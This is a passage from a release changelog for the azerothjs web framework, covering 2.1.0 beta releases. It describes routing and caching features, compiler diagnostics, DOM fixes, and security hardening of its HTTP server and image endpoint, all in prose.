  multi-tenant table written the obvious way could render one tenant's layout and data under the
  other tenant's URL with that tenant's guards never running. Identity is now the POSITION in the
  tree: the match compares the whole matched chain, and level keys are interned per chain prefix.
  Two routes that share a layout still share that layout's loader entry, and a route with its own
  position now runs its own loaders and its own guards. No API change.

- **A release that bumped versions could not pass its own gate.** The VS Code extension's
  lockfile restates the extension's version, the release script's editor check requires that
  pair to agree, and the bump rewrote only the manifest: the lockfile is regenerated after the
  publish, because only then do the versions it resolves exist. From the bump until that
  regeneration the tree was therefore inconsistent by construction, and that window is exactly
  when the release runs `npm run verify` - the suite that runs the editor check against the
  live tree. Eight specs failed and the release aborted mid-bump with every version file
  already rewritten. Only a resumed release (`--no-bump`) ever survived, which is how the check
  shipped looking healthy. The bump now moves both statements of that version with the
  manifest, and refuses a replace that lands on only one of them or touches a resolution.

## [2.1.0-beta.2] - 2026-08-14

### Security - hardening across the server stack

A pass over the HTTP kernel, the request lifecycle, the image endpoint, the SSR seams and
schema validation. These are the behavior changes a consumer will notice.

- **Error responses now reach your middleware.** An error raised by `throw` used to skip
  the wrapper chain entirely, so `app.use(cors(...))`, `securityHeaders`, `requestId` and
  `rateLimit` never touched it - a browser saw an opaque CORS failure instead of your 401.
  Thrown errors are now mapped inside the dispatch, so every wrapper decorates them, and a
  wrapper that throws is mapped at its own boundary and decorated by the wrappers outside
  it. `pipeline()` composes the same way.
- **A serializer returning a `Response` keeps the error's mandated headers.** Choosing
  `application/problem+json` used to silently drop `Set-Cookie` (so sign-out stopped
  signing out), `Allow` on a 405, and `Retry-After` on a 429. They are merged onto a copy
  wherever the serializer left them unset, so a shared `Response` never accumulates one
  request's headers for the next.
- **Request teardown runs inside the request.** `onRequestCleanup` callbacks, the cleanup
  error observer and error serialization all ran outside the request's async context, so
  `createStore` handed every request's teardown the SAME process-wide instance. They now
  re-enter the request scope, teardown registered from inside a cleanup is drained rather
  than dropped, and neither a throwing cleanup nor a throwing observer can strand the
  response.
- **A dropped SSE client no longer leaks.** A disconnect left the response stream unsettled
  forever, retaining the response, the stream, the reader and the socket for every client
  that closed a tab or slept a laptop. Disconnect now ends the stream. Teardown registered
  by a producer after its first `await` is no longer dropped either.
- **`X-Forwarded-Host` / `-Proto` are read from the right.** With `trustProxy` they took
  the FIRST entry - the attacker-controlled end - so a forged header could point
  `context.url` at another host and any absolute link built from it. All forwarded-header
  readers now share one right-indexed helper with `clientIp`'s hop semantics; `trustProxy`
  accepts `trustedHops` to match.
- **The image endpoint refuses non-images.** `/_image` served the upstream `Content-Type`
  verbatim, so an allowlisted origin fronting user uploads could return attacker HTML on
  your own origin - cached immutable. The type is now allowlisted with a 415 otherwise, and
  image responses carry `nosniff` and `content-disposition: inline`. The ETag covers the
  full variant, not just the source.
- **The OpenAPI explorer fails closed.** The production gate required `NODE_ENV` to be
  exactly `production`, so an unset variable - or `prod`, or a runtime without
  `process` - published `/openapi.json` and `/docs` unauthenticated. They now register
  only when `NODE_ENV` is exactly `development`, or when `public: true` says so.
- **CSRF and cookies stop breaking sign-out.** `csrfCookie` threw on any 204/304 (a
  cookie-less health check answered 500 and log-flooded); `expireCookie` threw on the
  framework's own `__Host-`/`__Secure-` names, so the documented sign-out left the user
  signed in. Both are fixed, and a same-origin POST rejected behind a TLS terminator now
  names `trustProxy` in its diagnostic instead of failing mutely.
- **Uploads and limits.** `maxPartBytes` is enforced on parts the consumer never reads and
  no longer depends on socket chunking (an oversized part could pass, or report a
  misleading "malformed" 400 instead of a 413); the multipart preamble is capped; part
  header values reject bare CR/LF. The rate limiter no longer locks out every new key once
  its map saturates, and saturation is observable.
- **Rendering.** CSP nonces are escaped at every interpolation site and refused outright if
  they are not valid CSP tokens; `<script>`/`<style>` content properties are serialized in
  string mode, so a JSON-LD block written as `textContent` reaches crawlers instead of
  shipping empty; the head-splice anchor is computed once, so collected CSS containing a
  head-close token cannot displace the loader handoff.
- **Schema.** A `string({ pattern })` built with a `/g` or `/y` regex alternated between
  accepting and rejecting the same valid input across requests - the pattern is now
  stateless per validation. `record()` builds a null-prototype object, and the truncation
  flag no longer claims a drop at exactly the issue limit.

### Changed

- `requestId` no longer trusts an inbound `x-request-id` by default, matching `clientIp`,
  `securityHeaders` and the adapter. Pass `trustInbound: true` to keep the old behavior.
- A router created outside any ownership scope - the app-lifetime singleton the README
  models - now owns its own reactive root instead of warning that its effects have no
  owner. A router created inside a component still disposes with that component.
- `serveH2c` applies the same socket timeouts `serve` does, plus HTTP/2 session flood
  limits.
- Every streaming response is monitored to its true end so late-registered teardown always
  runs. Measured cost: about 0.6 microseconds per chunk (2% on a 10MiB file served in
  64KiB chunks, against an in-memory baseline with no socket write).

### Fixed

- `<Link>` kept every reactive attribute you passed through it alive. It resolved each one
  when the link was built, so `data-*`, `aria-*`, `id` and `style` rendered their first
  value and then never changed - silently, with nothing thrown, while the same attribute
  written on a plain `<a>` stayed live. A scroll-spy nav whose `aria-current` never moved is
  the shape this takes in practice. Event handlers and `ref` are unaffected, as before.
- `<Outlet />` written with no children now explains itself. It has never been able to reach
  the layout's nested content from that position - a layout forwards it explicitly, as
  `{ Outlet({ children: props.children }) }` - and the failure said only
  `Cannot read properties of undefined`.
- `json(undefined)` no longer throws a raw `TypeError`, reachable through a declared
  optional 200 schema.
- The typed client wraps its success-path JSON parse, so a 2xx that is not JSON surfaces
  the documented error shape instead of a bare `SyntaxError`.
- `staticFiles` mounted at a volume root serves files again.
- `manage()` removes its listen-time error listener, so a later server error reaches a
  handler instead of killing the process.
- CORS preflight no longer collapses multiple `Set-Cookie` headers into one, and a
  credentialed `'null'` origin is refused in every configuration form.
- `ipBucket` treats every spelling of a mapped IPv4 address as one host.
- The declaration emitter now says so when it skips an out-of-root `.azeroth` module,
  instead of leaving a linked workspace with working runtime and no types.


### Added - the app-level data cache: `cached`, `revalidate`, and loader keying

The framework now has one answer to "who fetched this, and when is it fetched again."
A `cached(name, fetcher)` family names a shared key space: every reader of one key -
two components, a route loader, a prefetcher - shares one entry and one in-flight
request, and `revalidate(fn)` (or `revalidate(fn, args)`, or bare `revalidate()`)
marks entries stale, refetches the watched ones, and RESOLVES WHEN THEY SETTLE, so a
mutation can finally sequence on its data landing. Entries are owned by the store
scope: app-wide in the browser, strictly per-request on the server - a server process
never shares an entry across requests, by construction, including on servers that
never installed the request root (reads there simply bypass the cache).

- ROUTE LOADERS are keyed by their actual inputs: the route, the params bound at or
  above its level, and - when the route declares a `search` schema - the parsed,
  normalized output of that schema. A leaf `:id` navigation therefore re-runs ONLY the
  leaf's loader; the layout's data holds, its element tree holds, and nothing refetches
  above the change. Routes without a `search` schema keep their full query dependency
  (query-only navigations still refetch them), so declaring a schema is the opt-in to
  fine-grained search keying - and the loader then receives the parsed output, defaults
  and coercions applied. `args.parent` now resolves from the parent level's cache
  entry, so a child re-running alone still receives its parent's data.
- NAVIGATION over retained entries serves synchronously - returning to a page you left
  shows its data with no loading flash, revalidated once in the background
  (`fresh: Infinity` opts a family out; `retain` bounds how long an unwatched entry
  lives). `Resource` gains `refreshing` - true while a background revalidation runs
  with data on screen; `loading` keeps meaning "nothing to show yet" - and `refetch()`
  now returns a promise that settles with the fetch it forces. `router.revalidate()`
  (or the `useRevalidate` composable) re-runs the current page's loaders through the
  same machinery.
- SSR HANDOFF: the wire format now carries the deployment's build id and the page's
  produce time. A hydrating client adopts server data as already-settled shared
  entries - zero refetches on hydration - and a page served STALE from a page cache
  heals itself once after hydration instead of pinning its age into the cache;
  build-static pages adopt fresh forever. Old-format payloads are rejected cleanly
  (the client just fetches).
- Failures are never cached: an errored entry serves its retained value beside the
  error, never retries in a spin, and any NEW reader retries it. The same rule now
  applies to lazy route chunks - a chunk that failed to download retries on the next
  demand instead of poisoning the route for the session.

### Added - `useHead`, the document-head runtime

The framework can now express "this page has a title." `useHead` declares a component's
contribution to the document head - title (with `titleTemplate` composition, `%s` marks
the slot), meta by name/property/http-equiv, links, and JSON-LD data blocks - with
nesting as precedence: a leaf's declarations win over its layout's for the same key and
fall back on disposal, riding the route tree's retention.

- SERVER: values resolve at declaration, inside the request; the collected head is
  spliced into the shell with content-only title surgery (your shell's `<title>`
  attributes survive, its original text is stamped for the client's restore), keyed
  replacement of matching shell metas/canonical (media is part of a meta's identity, so
  paired theme-colors stay paired), and appended marked elements. SEO-critical facts
  belong in route LOADERS, which settle before the render - a streamed page's head
  flushes with the first bytes and no crawler class can miss it. Head declarations
  reached only inside a streamed Suspense continuation are dropped with a DEV
  diagnostic (the flushed head is physically immutable); the live page converges after
  hydration.
- CLIENT: navigation updates the head in place - one element per key, adopted from the
  server markup by marker, removed or restored on route disposal. Getter values are
  live: a loader-derived title, OG tag, or JSON-LD block tracks its data across
  navigations.
- SAFETY: no raw-HTML input exists; title text, attributes, and JSON-LD each pass
  through the one escaping vocabulary (`JSON-LD` uses the inert-JSON rule, and carries
  the per-request CSP nonce when one is configured); hostile URLs are dropped with a
  diagnostic, never written.
- `renderToDocument` prefers a collected title over its static option; `renderToString`
  users compose `collectHead()` beside `collectStyleSheet()`. Also fixed along the way:
  a render that throws after registering scoped css or head facts can no longer leak
  its frame into the next request's document.

### Changed - the per-segment route tree (nested layouts now RETAIN)

`<Routes>` used to rebuild the whole matched chain on every navigation: any match change
re-invoked every layout, so a persistent sidebar lost its element, its scroll position and
its input state on every leaf click. Navigation now rebuilds exactly the segments whose
IDENTITY changed - the route object at that level, or the params its own pattern binds -
and retains every ancestor: same DOM node, no component body re-execution, state intact.

- A layout's `children` prop is now a SLOT HANDLE, an opaque non-callable object the layout
  places (through `<Outlet/>`, `{ props.children }`, or a hand-written `h()` tree). A slot
  has one live placement at a time; disposing it (a `<Show>`-wrapped outlet toggling away,
  an `ErrorBoundary` reset) re-arms the handle and a re-placement REMOUNTS the segment.
  A layout test that matched `props.children instanceof Node` should place it instead.
- A param bound by a segment's own pattern REMOUNTS that segment (fresh state per `:id`,
  exactly the old leaf behavior); ancestors are retained. Query and hash changes retain
  everything.
- `useParams()` and `location().params` now derive from the GUARDED match: during an async
  guard hold a rendered screen keeps observing the params it was rendered with, and under
  an async boot guard both are `{}` until first acceptance while `pathname` shows the URL.
- Transitions and focus happen at the OUTERMOST REBUILT segment: the route `transition`
  prop plays its classes on the changed slot's content only, retained ancestors never
  animate, and focus lands in the arriving segment (`[data-route-focus]` wins). The
  fallback swap focuses too, and swaps instantly by design.
- Hydration adopts the chain per segment inside nested `azc:outlet` ranges, preserving
  server node identity per level; a version-skewed page (pre-retention markup) falls back to a
  clean client render with a skew-specific message. Hydration descriptors now adopt under
  their CREATION owner, so context (`RouterProvider`, themes) reaches content built during
  the walk - a `<Link>` inside a hydrated `<For>` row previously threw "found no router"
  and left the page inert.
- Element destroy hooks now run for single-element rebuilt branches (the old fast path
  skipped them); a routed leaf's placed `<Outlet/>` yields an empty marker range instead
  of a placeholder `<span>`; a retained layout's `useLoader().loading()` flips across a
  leaf refetch; Portals ride their segment (retained with it, disposed with it, kept
  through a leave animation).

### Added - `style { }`, a `.azeroth` file's own stylesheet

A `.azeroth` file could compose TypeScript and markup, and not CSS. It can now:

```azeroth
style
{
    .card { padding: 1rem; border-radius: .5rem; }
    .card:hover { background: var(--hover); }
}

export default component Card
{
    <article class="card">...</article>
}
```

The compiler rewrites `.card` in the CSS **and** `class="card"` in the markup to the same
content-hashed name. That is the whole justification for the syntax: it needs simultaneous
knowledge of both languages, which is exactly what neither of them has alone. Everything else
about the section is deliberately nothing - the body is plain CSS, never parsed, so nesting,
`@media`, `@layer`, `@supports`, `@keyframes` and whatever CSS adds next all work because
nothing looks at them.

- **One section per file, at module level.** A stylesheet belongs to the file, not to an
  instance. `style` is admitted as a SECTION rather than a keyword, under a new rule in the
  compiler's STABILITY.md - the keyword rubric requires a construct to track or dispose, and CSS
  does neither.
- **Only static class syntax is rewritten**: `class="a b"` per token, and `class:name={cond}`.
  `class={expr}` and `classList({ ... })` hold TypeScript values the compiler cannot read, so
  they are left alone; the `css` template still returns the scoped names for those. A class the
  section does not define is left alone too, so global stylesheets and utility frameworks are
  untouched.
- **Element, id and attribute selectors stay global.** `div { margin: 0 }` in a section applies
  page-wide, exactly as it reads.
- **`style` stays an ordinary identifier.** `el.style`, `const style = ...`, `{ style: x }` and
  the `style="..."` attribute all keep their meanings. Written anywhere the section shape is not
  recognised - inside a component body, or after a line missing its `;` - it is now the error
  `azeroth/style-section` instead of reaching TypeScript as CSS and producing `Cannot find name
  'red'`.
- **Editors** get CSS completion, hover and colour swatches inside the section, the classes it
  defines are indexed for `class="..."` completion and go-to-definition, and TypeScript reports
  nothing inside it. JetBrains colours the keyword; injecting the CSS language into the block
  there needs a non-flat PSI and is not in this release.
- The hash and the selector rewrite moved into `azerothjs/semantics`, so a section and a
  hand-written `css``` produce byte-identical class names. Two implementations of that rewrite
  would drift on a name and the page would render unstyled with nothing to see in a diff.

Nothing about existing files changes: a module with no section compiles exactly as before, and
`import './styles.css'` at module level always worked and still does.

### Changed - the compiled contract moves to v3 - BREAKING for prebuilt output

Every compiled component now opens an ownership scope of its own, so the work a component creates
is torn down with the component rather than with whatever root happened to be rendering it. That
changes the emitted vocabulary, and a `style { }` section adds one more emitted name
(`registerStyle`), so `EMITTED_CONTRACT_VERSION` and `RUNTIME_CONTRACT_VERSION` both move
1 -> 3.

Lockstep releases cover the normal case. What this affects is PREBUILT compiled output: a
published `.azeroth` library's `dist`, or a stale application bundle, compiled against an earlier
contract and loaded against this runtime. That combination now fails at load with a message
naming both versions, rather than misbehaving several components deep. **Rebuild any prebuilt
`.azeroth` package against this release.**


### Fixed

- **A markup value placed twice rendered differently on each side.** `const frag = <b/>;` then
  `<p>{frag}{frag}</p>` serialized two copies on the server and mounted ONE on the client, because
  appending the same node twice moves it. That is a real divergence and GRAMMAR makes mode
  equivalence unconditional, so it is now reported as `azeroth/markup-value-reused`, pointing at
  the placement the client discards. It is a WARNING rather than an error: the rule decides
  placement from syntax alone, and on this codebase every syntax-only judgement about what an
  author meant has eventually refused a valid program. It reports; it does not fail the build.

- **A duplicate `<For>` key was invisible on the server.** The client warns and tears the
  displaced row out on its next update; the server said nothing, so a page developed and reviewed
  server-side shipped a defect whose only warning appeared where the author never looked. The
  server render now reports it too. Nothing about the OUTPUT changed - a duplicate renders every
  row in both modes, which is why this was a diagnosis gap rather than a divergence.

- **A `<For>` without `key` served and then died.** `key` is required by `ForProps` and called
  unconditionally on both the reconcile and hydrate paths, but nothing enforced it: SSR rendered
  the rows and the client threw `props.key is not a function` on mount. It is now the compile
  error `azeroth/for-missing-key`, and `<For>` itself refuses the shape before the string-mode
  branch so both writers agree. A runtime index fallback was rejected deliberately - the type
  forbids keyless rows, and index keys break identity on reorder.
- **A `<For>` row that is not an element.** The row-shape rule exempted ANY expression child, so
  a function REFERENCE (`{renderRow}`) rendered on the server and threw inside `insertBefore` on
  the client, and a bare hole with `let=` threw in both modes. The exemption is now function
  LITERALS only, which the callback-children rule already names.
- **Markup rules were blind to markup held in a statement.** Duplicate attributes, reserved event
  names, row shape and the rest applied in markup position and to module scope, but not to
  `const frag = <div/>` inside a component - so the same mistake was an error one line and
  silent the next. Statement and effect bodies are walked too.
- **A compiled module could ship a bare `__azRow`.** Row markers are transport that only the
  statement lowering strips, and a keyword-free module-scope helper skipped that lowering - the
  module threw `__azRow is not defined` at load. Markers can no longer survive emission.
- **An `each=` the compiler could not follow silently unwired its row fields.** Only `NAME`,
  `NAME.rows()` and `NAME.rows` linked, so `each={rows.rows().filter(...)}` - filtering or sorting
  rows for display, the ordinary reason to hold an array form - emitted a dead write onto the
  `{ key, form }` record while the projection kept typing the field as present. Spellings that
  RESELECT rows now link: `filter`, `slice`, `toSorted`, `toReversed`, a `toSpliced` that only
  removes, a spread copy, guarded forms whose other branch is an empty array (`cond ? rows.rows()
  : []`, `?? []`, `|| []`), and chains of those. `map` stays unlinked on purpose - it replaces the
  elements - and so does a one-hop alias, which nothing in the expression can resolve.

  A spelling that does NOT link leaves its row fields raw, and that is left SILENT. An earlier
  version of this release reported it, by asking whether the `each=` mentioned an array form.
  Six rounds of adversarial review showed the question cannot be answered from syntax:
  `rows.values()` is a documented getter returning plain objects, `rows.isValid() ? list : []`
  names the form only in a guard, `list.slice(0, rows.values().length)` only in an argument, and a
  helper parameter named like the row is correct when it receives the row. Every one of those was
  refused with an unsuppressable build error on code that compiles and renders correctly, so the
  guess was withdrawn rather than patched a seventh time. What remains is decidable: an exact
  disagreement between a row's own fields and the name-keyed registry the emitter wires by.

- **An option changing in place left its select stale.** The observer watched `childList` only,
  and the framework's own reactive write is a DOM property assignment that emits no mutation
  record at all. The write site settles the owning select now, and the observer also takes
  `characterData` and a filtered `value` attribute for text-valued options and outside writes.
- **The API client's response cap ran after the whole body was buffered.** `readJsonBounded`
  called `response.text()` - exactly as unbounded as the `response.json()` it exists to replace -
  so the memory was spent before the limit was consulted, and the check counted UTF-16 code units
  rather than bytes, letting 3-byte characters reach three times the configured cap. It streams
  now, cancels at the first byte over, and counts bytes.
- **An unreachable image upstream reported an internal error.** A DNS failure, refused
  connection, TLS error or timeout surfaced as 500 `internal`, pointing operators at their own
  server during a CDN outage; these are 502 and 504 `image-upstream` now. A malformed remote
  `src` answers 400 rather than 500 - the prefix gate admitted strings that are not URLs.
- **The contract-version failure told half its readers the wrong remedy.** One sentence covered
  both directions, but stale COMPILED output is rebuilt and a stale RUNTIME is upgraded. The
  message now names which side is behind, and accepts a module URL for callers that have one.


- **`bind:` (and `class:`/`style:`) only worked in the component's markup position.** Markup
  embedded anywhere else - a hole (`{ cond ? <input bind:value={draft} /> : null }`), a statement
  (`const row = <input bind:value={draft} />`), a render-function attribute - had its bind, class
  and style expressions rewritten twice: once eagerly at emission and once by the outer pass that
  owns embedded code. A state read `draft` became `draft()()`, so the value never updated and
  the write-back threw on the first keystroke. All emission sites now defer to the single outer
  rewrite, and compiled-and-executed regressions cover both directions of the binding in every
  position.
- **The `bind:` target rule now covers the whole contract.** `bind:p={lvalue}` requires a
  writable reactive lvalue; the valid set is exactly a `state` name, a `form` field path, and
  an array-form row field. Every other target the compiler can resolve is now
  the compile-time error `azeroth/bind-target-not-reactive` naming what the target actually is:
  a `derived`/`deferred` value, a bare `form`/`store`/`resource`/`stream`/`selector`
  handle, a prop (dotted or destructured), a plain or destructured local, a module-scope variable,
  an import, a function parameter, a row binding - including through holes and shadowing, where a
  nested `state` correctly wins over an outer local - a `store` dotted path (the handle is a
  function, so no path through it can reach its state), a form field the compiler cannot verify
  because the form initial object is not a plain literal, and a target that is not an assignable
  expression at all (`(x)`, `x + y`, `x()`, an optional chain), which previously compiled into
  a module that was not valid JavaScript. Module-scope statement markup answers to the same rule.
  Dotted targets are classified from the AST and canonicalized, so whitespace, comments, or a
  line-wrapped dot cannot slip a rejected chain past the rule - and wrapper spellings of a VALID
  chain (parentheses, a non-null assertion, bracket access: `(login).email`, `login!.email`,
  `login["email"]`) are rejected with the plain spelling, because they parse to the same chain
  but defeat the emitter rewrite and would bind raw, unwired values. Row-form linkage is
  LEXICAL: each `<For>` binds its own row to its own array form, a row name claimed by two
  different forms (or shadowing a plain row) is rejected with a rename since the emitter wires
  row fields by name, an unknown row field is named, and a `<For>` inside an expression hole
  now registers its rows so hole-position row binds actually wire. A path deeper than one field
  level, an empty or comment-only target, and `this`-rooted targets are all precise errors.
  Row collisions are judged PER FIELD, matching what the emitter actually wires: rows route
  through their own `.form`, so two forms sharing a row name and a field are fine, and only a
  field the name-keyed registry mis-claims or drops is rejected. A row bind inside an expression
  hole now emits through the getter (`row().form.setValue(...)`) and is RENDER-tested, wrappers
  on `each=` no longer sever the row linkage, a non-identifier form key is named unbindable,
  and no handle message recommends a spelling the compiler rejects. The detached `each=`
  getter (`each={rows.rows}`, no call - inside the For contract and working at runtime) now
  links its rows instead of silently severing the form wiring, and a `<For>` held in a
  statement registers like every other position. Hole READS report the one case
  that is decidable from the two tables alone (`azeroth/row-name-collision`): a row whose own
  field the name-keyed registry drops because another same-named row registered last - a read
  that stays raw and finds nothing - plus destructured (`const { qty } = row`) and bracket
  (`row["qty"]`) reads of a linked row, which the rewrite never matches, so they read the
  `{ key, form }` record and render empty. Softer read reporting - flagging a read because the
  registry merely CLAIMS the name over a helper parameter or a plain local - was withdrawn with
  the intent heuristics (see the `each=` entry): a helper called WITH the row is correct, and no
  syntax-only test could tell it apart. A plain row sharing a claimed field still errors where it
  is decidable, on the BIND. Field advice is unicode-correct, and reserved-word field names are
  too: `login.class` genuinely wires, so the advice recommends it instead of calling it
  unspellable. Array forms are covered in kind: a dotted bind
  through the `form name[]` handle is rejected (its rows carry the fields), a row iterating an
  array form whose blank-row object is not a plain literal is rejected as unknowable, and no
  handle message ever recommends a spelling the compiler itself refuses. `bind:value` on a static
  `type="file"` input is the new error `azeroth/bind-file-input`: browsers never round-trip a
  file input's value. Targets the compiler cannot resolve are left alone, and every offending
  bind is reported, not just the first per name.
- **A `deferred` write was rejected as "a `derived` value".** The read-only guard now names
  the actual keyword, in the semantic diagnostic and the codegen backstop alike, and the semantic
  phase now covers `deferred` writes at all - previously only the build caught them, so the
  editor showed nothing.
- **`<select multiple>` fanned out a selection the user could not undo.** The write-back reduces a
  selection to a set of VALUES, so with duplicate `<option>` values - legal HTML, and ordinary in
  `<For>`-rendered rows - re-applying it selected every option carrying a wanted value. One click
  selected rows the user never touched, and a later click could not deselect them, because the
  match check agreed with the fanned-out state and never repaired it. The first option per value
  is selected now, which is what the single-select path has always done.
- **`bind:` accepted targets it could not actually bind.** The grammar requires a writable
  *reactive* lvalue, and the compiler only enforced the writable half: a `derived` target was
  rejected, but a plain `let` compiled to a half-dead binding - typing updated the variable while
  nothing could ever update the input, because the value effect closed over a non-reactive local
  and never re-ran - and a `const` target threw on the first keystroke. A `<For>`/`<Show>` row
  binding was worse still: it compiled to an assignment to a call and threw at runtime. All three
  are now the compile-time error `azeroth/bind-target-not-reactive`, pointing at the bind
  attribute and naming the fix, whether the markup is in the component's markup position or held
  in a statement (`const row = <input bind:value={a} />`). Bindings to `state` and form fields
  are unchanged.
- **`createResource` accepted a value where it needed a function.** `resource r = fetch(url)` -
  a forgotten thunk - reached the primitive as a promise and surfaced "fetcher is not a function"
  asynchronously through `error()`, far from the call that caused it. It now fails at the call,
  like every sibling primitive. The `with { source }` form is covered too: there the value lands
  in the second argument, where a promise would otherwise be mistaken for the options bag and the
  source key served as the fetched data.

- **`<select>` never took its value when the options were not there yet.** `<select>.value` is the
  one DOM property decided by an element's CHILDREN: assigning it while no matching `<option>`
  exists is a silent no-op, and assigning a value nothing carries clears the selection outright.
  Options that arrive from `<For>`, a `<Show>`/`<Switch>`/`<Dynamic>` reveal, a `<Portal>`, a
  streamed chunk, or an animation-deferred removal therefore left the control showing the browser
  default while application state said otherwise - and a form submitted that default. A written
  select now keeps its value as an INTENT and re-applies it whenever its own subtree changes, so
  the repair happens before the browser paints. The intent is match-gated (it never clears a
  selection to chase a value no option carries), user-owned (a pick that DIVERGES from it stops it
  being re-applied), and persistent (an option removed and re-added is recovered).
  `<select multiple>` binds to an array in every mode, including the `bind:` write-back, and an
  empty array clears. `form.reset()` lands on the framework's value rather than option 0.
- **The server expressed a select's value as an attribute that does not exist.** `<select>` has no
  `value` content attribute, so SSR emitted inert markup and the first paint - and the JS-less
  render - showed the wrong option, disagreeing with the client. The selection is now written as
  `selected` on the matching `<option>`, including the whole set for `<select multiple>`, and for
  options that only arrive in a later streaming chunk. A statically-known select value is no
  longer baked into the compiled template, where no writer was left to apply it.
- **ARIA state attributes were written as HTML boolean attributes.** `aria-expanded={false}` was
  removed entirely and `={true}` written as `aria-expanded=""`; both are wrong, and the first
  silently collapses "collapsed" into "not expandable". ARIA values are strings now - "true" and
  "false" - while real boolean attributes such as `disabled` are untouched.

  This covers the compiled template as well as the DOM and SSR writers. A literal
  `aria-expanded={false}` is a compile-time constant, and constant attributes were folded into
  the template with HTML-boolean semantics, so the attribute was decided before any writer ran and
  vanished from the markup. A boolean-valued `aria-*` now stays a binding and reaches the writers
  that know the rule; a string-valued one still folds.
- **A `lazy:` route hydrated into a dead page.** `<Routes>` claims nothing while a chunk is in
  flight, and the run that finally adopted it happened after hydration's synchronous window had
  closed - so it built fresh DOM over the server's markup and the adoption failure escaped as an
  unhandled rejection, leaving markup that looked right and did nothing. Hydration is now a pass
  with a lifetime rather than a stack frame, and a deferred adoption failure degrades to a clean
  client render instead of vanishing.
- **A query-only navigation did not re-run loaders.** `query` is part of a loader's documented
  arguments, but the loader resource depended only on the matched chain, which is deliberately
  query-blind - so `?q=a` to `?q=b` never re-ran and a search page could not load its own search.
  A hash-only change stays cosmetic.
- **A guard veto double-applied the base path.** The accepted path was stored base-prefixed and
  fed back through the navigator, which prefixes it again, so a veto under `base: '/app'` wrote
  `/app/app/...` into history and every later link resolved one level too deep.
- **An async `routes.stream` handler's rejection was discarded.** The handler's promise was
  dropped, so a rejection ended nothing: the response body never terminated, no error hook fired,
  and heartbeats kept the dead connection alive. A synchronous throw was always handled, which is
  why it went unnoticed.
- **The image proxy followed redirects and buffered before checking its size cap**
  (`@azerothjs/kit`). The origin allowlist was applied only to the requested URL, so an
  allowlisted origin - or an open redirect on one - could send the fetch anywhere the server could
  reach; redirects are refused now. The byte cap was compared after the whole body had been read,
  making it a report rather than a limit; the body is read incrementally and cancelled at the
  first byte over, and a declared `content-length` over the cap is refused before any read.


## [2.1.0-beta.1] - 2026-08-08

### Added - the production-completeness pass: SSG enumeration, ISR, streaming SSR, server actions, images

Five capabilities, each riding the pipeline that already existed rather than a parallel one:

- **SSG over parameterized routes** (`@azerothjs/kit`): `staticParams` on a `render: 'static'`
  route enumerates the param sets the build prerenders; `mountPages` serves the written files
  static-first with unlisted params falling through to live SSR. Invalid param values fail the
  BUILD, never become a path segment.
- **ISR** (`@azerothjs/kit`): `revalidate: seconds` on a static route serves from a pluggable
  page cache (`MemoryPageCache` default, `FilePageCache` atomic-on-disk) - fresh within the
  window, stale-while-revalidate past it with single-flight regeneration; build output seeds
  the cache through file mtimes; failures keep the old copy; redirect/veto/404 outcomes drop
  the entry so a guard is never masked. Responses carry `age` and `x-azeroth-cache`.
  The cache key is the request path plus its query, so `?q=a` and `?q=b` are different pages
  and `useSearch()`/`useQuery()` read what the visitor actually sent; parameter ORDER is
  normalised, so `?a=1&b=2` and `?b=2&a=1` share one entry. Only a request with no query can
  be seeded from a prerendered file, because that file was rendered without one. Both caches
  are bounded (`maxEntries`, default 1000; `FilePageCache` evicts oldest-first by mtime) since
  a query-aware key makes cardinality a function of traffic. Entries are stamped with the
  build's identity, so a deploy never serves the previous build's HTML. `FilePageCache`
  creates its directory, and re-creates it if it is removed while the server runs.
- **Streaming SSR** (`azerothjs` + `@azerothjs/kit`): `renderToStream` flushes the shell with
  `<Suspense>` fallbacks in place, fetches resources eagerly on the server, and streams each
  settled boundary as an out-of-order swap chunk carrying its data seeds - hydration adopts
  the final DOM with zero refetches. `render: 'stream'` is the kit's one-field form; redirects,
  vetoes, and HEAD stay buffered. Failures and timeouts degrade to exactly the buffered
  behavior. A streamed response carries `x-accel-buffering: no` and `cache-control: no-cache`
  but NOT `no-transform`, so `compressResponse` can encode it: the per-chunk flush keeps the
  shell decodable within milliseconds instead of holding it until the last boundary settles.
- **Server actions** (`@azerothjs/http`): `routes.action(path, spec, handler)` - POST-only,
  param-free, wire-identical to JSON routes - surfaces on the typed client as a directly
  callable function. New `csrfCookie`/`csrfProtect` (double-submit cookie + origin policy,
  web-crypto only, zero deps) guard browser mutations, the client auto-mirrors the token, and
  `applyFieldErrors` lands a 422's field map on a form in one call.
- **Images** (`azerothjs` + `@azerothjs/kit`): `<Image>` emits ladder-snapped responsive
  markup (no layout shift, lazy by default); the kit's `/_image` endpoint serves it with
  content-hash keys, immutable caching, ETag revalidation, and static-serving's path
  containment. The framework ships NO codec: without an adapter the endpoint is a caching
  passthrough; `ImageAdapter` is the one-method seam for apps that want transforms.
- **`date()`** (`@azerothjs/schema`): the Date wire codec - ISO 8601 string on the wire, Date
  at both ends, the OpenAPI document says `format: date-time`, and the typed client's returns
  say `string` through the new `Wire<T>` projection.

Alongside the pass: `mountPages` now serves `/assets` with `public, max-age=31536000,
immutable` (hashed build output earns it), and the `ssr: false` client substitution gained
the missing `ssrMarkersActive` export parity in `render-mode-client.ts` - a latent resolve
failure fixed in passing.

### Changed (http, language-server, azerothjs) - the linked guides now ship to npm

`packages/http/README.md` links `./docs/api.md`, the most complete account of the typed API
surface, and `@azerothjs/language-server`'s README links its own guide - but `files` listed only
`dist`, so `docs/` never entered the tarball and both links were dead for anyone reading the
package on npm. `docs/` now ships for `@azerothjs/http`, `@azerothjs/language-server` and
`azerothjs` (6 files, the `.azeroth` language reference among them).

### Fixed (docs) - published examples that could not run

Copied literally into a clean project, several documented snippets failed. The root README and
`packages/http/README.md` imported `serve` and `handleShutdownSignals` from `@azerothjs/http`,
where they do not exist - the adapters live on the `/node` subpath, and the import threw
`SyntaxError: does not provide an export named 'serve'`. `azerothjs/docs/form.md` used the
`<For>` callback child that 2.0 removed, in place of `let=`/`index=`. Nine of the twenty-one
`.azeroth` blocks across the documentation - including the hero snippet in BOTH top-level
READMEs - emitted `azeroth/interpolation-spacing` warnings, so a first-time user's first build
was never clean. `<Suspense>`'s required `on` prop had no code example anywhere, and
`packages/http/docs/api.md` presented "four route kinds" as authoritative without mentioning
server actions. Every example is now executed from a clean project against the packed tarballs
rather than only re-read.

### Fixed (create-azeroth) - `npm start` served a 404 homepage on a fresh fullstack scaffold

The generated `server/.env` carried `NODE_ENV=development`, copied from the example so the
devtools token could be written into it. That pinned the mode for `npm start` as well - the
command the template's own README calls "Production: one origin serving the API and the built
